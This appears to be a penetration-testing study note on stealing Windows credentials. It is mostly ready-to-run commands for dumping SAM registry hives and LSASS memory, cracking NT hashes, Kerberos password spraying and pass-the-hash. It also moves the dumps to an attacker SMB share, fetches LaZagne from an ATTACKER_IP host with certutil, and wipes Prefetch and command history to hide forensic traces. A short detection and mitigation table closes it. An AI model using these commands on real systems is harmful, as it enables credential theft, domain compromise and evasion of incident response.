# 🪟 19_Windows-PAsswords
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

#

> [!TLDR]
> **WHEN:** You have administrative access to a Windows host or valid domain credentials and need to extract passwords/hashes for lateral movement.
>
> **FLOW:** EXTRACT (SAM / LSASS / CredMan) → TRANSFER → CRACK (Hashcat) OR PASS-THE-HASH
>
> **PRIMARY CHECKS:** `reg save`, `rundll32 comsvcs.dll`, `pypykatz`, `secretsdump.py`, `kerbrute`, `cmdkey /list`
>
> **GOAL:** Recover plaintext passwords or NT hashes from the registry, memory, or credential stores to facilitate privilege escalation or domain compromise.

---

## 🎯 OBJECTIVE

Systematically extract and crack Windows password hashes or plaintext credentials. By targeting the SAM database, LSASS memory, or the Windows Credential Manager, attackers can bypass the need for complex exploitation and directly pivot to other systems using Pass-the-Hash (PtH) or cracked plaintext credentials.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Remote hash dumping (requires valid creds)
netexec smb 172.16.5.25 -u forend -p Klmcargo2 --local-auth --sam --lsa

# Kerberos username enumeration (stealthy)
./kerbrute userenum -d inlanefreight.local.local usernames.txt --dc 172.16.5.5
```

## Manual

### Local Credential Store Checks
```cmd
# List cached credentials in Windows Credential Manager
cmdkey /list

# Check for interesting targets (e.g., Domain:interactive, network resources)
```

> [!CHECK]  
> **Look for:**
> - `cmdkey` entries with "Local machine persistence" (can be used with `runas /savecred`).
> - LSASS process ID (via `tasklist /svc | findstr lsass`).
> - Registry hives (`C:\Windows\System32\config\SAM`, `SYSTEM`, `SECURITY`).

---

# 🧭 02 — DECISION TREE

```text
                     WINDOWS HOST ACCESSED
                          │
                          ▼
                 Do you have Admin/SYSTEM?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Local Extraction  Remote Extraction
              (SAM or LSASS)    (NetExec / secretsdump)
                    │           │
                    ▼           ▼
              Transfer Files    Extract Hashes Directly
              (Impacket SMB)          │
                    │                 ▼
                    ▼           Crack (Hashcat) OR PtH
              Extract Hashes          │
              (secretsdump /          ▼
               pypykatz)        Lateral Movement
                    │
                    ▼
              Crack (Hashcat) OR PtH
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Registry Hive Extraction (SAM/SYSTEM)

> [!WHEN]  
> You have local admin rights and want to extract local user hashes without dumping memory.

### EXPLOIT
```cmd
# 1. Save registry hives to temp location (Run as Admin)
reg.exe save hklm\sam C:\temp\sam.save
reg.exe save hklm\system C:\temp\system.save
reg.exe save hklm\security C:\temp\security.save

# 2. Transfer to attacker machine (via Impacket SMB Server)
# Attacker: sudo impacket-smbserver -smb2support CompData /tmp/
move C:\temp\sam.save \\172.16.5.200\CompData
move C:\temp\system.save \\172.16.5.200\CompData
```

### EXTRACTION & CRACKING
```bash
# Extract hashes using Impacket
python3 secretsdump.py -sam sam.save -system system.save LOCAL > hashes.txt

# Extract NT hashes and crack
grep ":::" hashes.txt | cut -d: -f4 > nthashes.txt
hashcat -m 1000 nthashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

---

## Attack Vector 2 — LSASS Memory Dumping

> [!WHEN]  
> You need domain credentials, cached passwords, or Kerberos tickets, which are held in the LSASS process memory.

### EXPLOIT (Living off the Land)
```cmd
# 1. Find LSASS PID
tasklist /svc | findstr lsass.exe

# 2. Dump memory using built-in comsvcs.dll (Run as Admin!)
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID> C:\temp\lsass.dmp full
```
*(Alternative: Use signed Microsoft `procdump64.exe -ma lsass.exe lsass.dmp`)*

### EXTRACTION (Linux)
```bash
# Transfer dump to attacker machine, then parse with pypykatz
pypykatz lsa minidump lsass.dmp > credentials.txt

# Extract NT hashes for cracking
grep "NT:" credentials.txt | cut -d: -f2 | sort -u > nt_hashes.txt
hashcat -m 1000 nt_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## Attack Vector 3 — Windows Credential Manager & LaZagne

> [!WHEN]  
> Users have saved passwords for RDP, network shares, or browsers, and you need a quick win without dumping LSASS.

### EXPLOIT
```cmd
# 1. Check for saved credentials
cmdkey /list

# 2. Impersonate user if "Local machine persistence" is set
runas /savecred /user:DOMAIN\username cmd.exe

# 3. Deploy LaZagne for comprehensive extraction
# Attacker: python3 -m http.server 8000
# Target: certutil -urlcache -split -f "http://ATTACKER_IP:8000/LaZagne.exe" C:\temp\lazagne.exe
C:\temp\lazagne.exe all -quiet -oN C:\temp\creds.txt
```

---

## Attack Vector 4 — Kerbrute (Kerberos Pre-Auth Attacks)

> [!WHEN]  
> You are performing external/internal reconnaissance and want to enumerate valid users or password-spray without triggering Event ID 4625 (Account Lockout).

### EXPLOIT
```bash
# 1. Username Enumeration (Safe, no lockouts)
./kerbrute userenum -d domain.local usernames.txt --dc 172.16.5.5 -o valid_users.txt

# 2. Password Spraying (Use cautiously, check lockout policy)
./kerbrute passwordspray -d domain.local valid_users.txt "Welcome2024!" --dc 172.16.5.5

# 3. AS-REP Roasting (Capture hashes for offline cracking)
./kerbrute userenum -d domain.local valid_users.txt --dc 172.16.5.5 --hash-file asrep_hashes.txt
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

# 🧪 04 — VERIFICATION

After extraction or cracking:

```bash
# Verify cracked hashes
hashcat -m 1000 nthashes.txt --show

# Verify Pass-the-Hash access
netexec smb 172.16.5.25 -u Administrator -H <NT_HASH>
evil-winrm -i 172.16.5.25 -u Administrator -H <NT_HASH>
```

> [!SUCCESS]  
> You have successfully recovered plaintext credentials or validated an NT hash, granting access to the target system or domain.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> LSASS dumping and registry extraction leave forensic artifacts. Clean up to maintain operational security.

### Action
```cmd
# 1. Delete dump files and saved hives
del C:\temp\lsass.dmp
del C:\temp\sam.save C:\temp\system.save

# 2. Clear Prefetch (if procdump/rundll32 was used)
del C:\Windows\Prefetch\RUNDLL32.EXE-*
del C:\Windows\Prefetch\PROCDUMP*.pf

# 3. Clear command history
doskey /reinstall
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WINDOWS CREDENTIAL EXTRACTION
│
├── 1. Verify Admin Access (`whoami /priv`)
├── 2. Choose Vector:
│      ├── Local Hashes → `reg save` (SAM/SYSTEM)
│      ├── Domain Creds → `rundll32 comsvcs.dll` (LSASS)
│      └── Saved Creds → `cmdkey /list` or LaZagne
├── 3. Transfer: Impacket SMB Server (`move` or `copy`)
├── 4. Extract: `secretsdump.py` (Registry) or `pypykatz` (LSASS)
├── 5. Action: Crack with Hashcat (-m 1000) OR Pass-the-Hash
└── 6. Cleanup: Delete dumps, clear prefetch
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Save SAM Hive | `reg.exe save hklm\sam C:\temp\sam.save` |
| Save SYSTEM Hive | `reg.exe save hklm\system C:\temp\system.save` |
| Dump LSASS (LOTL) | `rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID> C:\temp\lsass.dmp full` |
| Parse LSASS (Linux) | `pypykatz lsa minidump lsass.dmp` |
| Extract from Hives | `python3 secretsdump.py -sam sam.save -system system.save LOCAL` |
| Crack NT Hash | `hashcat -m 1000 hashes.txt rockyou.txt` |
| Crack DCC2 | `hashcat -m 2100 '$DCC2$10240#user#hash' rockyou.txt` |
| List CredMan | `cmdkey /list` |
| Kerbrute User Enum | `./kerbrute userenum -d domain.local users.txt --dc 172.16.5.25` |
| Kerbrute Spray | `./kerbrute passwordspray -d domain.local users.txt "Password123!"` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Registry Hive Dumping | Sysmon Event ID 1 (Process Creation) for `reg.exe save` | Restrict `reg.exe` usage via AppLocker/WDAC; monitor for large file transfers. |
| LSASS Dumping | Sysmon Event ID 10 (Process Access) targeting `lsass.exe` | Enable **LSA Protection** (RunAsPPL); deploy EDR to block `comsvcs.dll` MiniDump. |
| Pass-the-Hash | Event ID 4624 (Logon Type 3 or 9) with NTLM authentication | Enforce **Credential Guard**; disable NTLMv1/v2 network-wide; require Kerberos. |
| Kerbrute Enumeration | High volume of Event ID 4768 (TGT Request) from a single IP | Implement rate limiting on the KDC; monitor for anomalous pre-authentication failures. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **LSASS is the crown jewel of Windows memory.** While the SAM database only contains local hashes, LSASS holds domain credentials, Kerberos tickets, and sometimes plaintext passwords (via WDigest on legacy systems). Always prefer **Pass-the-Hash** over cracking if the hash is valid, as it is instantaneous and bypasses password complexity requirements. When dumping LSASS, use built-in LOLBins like `rundll32 comsvcs.dll` to bypass basic AV signatures, but be aware that modern EDRs heavily monitor this specific behavior.

> [!TLDR]  
> **1. Admin Access → 2. Dump (SAM/LSASS) → 3. Transfer (SMB) → 4. Extract (secretsdump/pypykatz) → 5. PtH or Crack.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

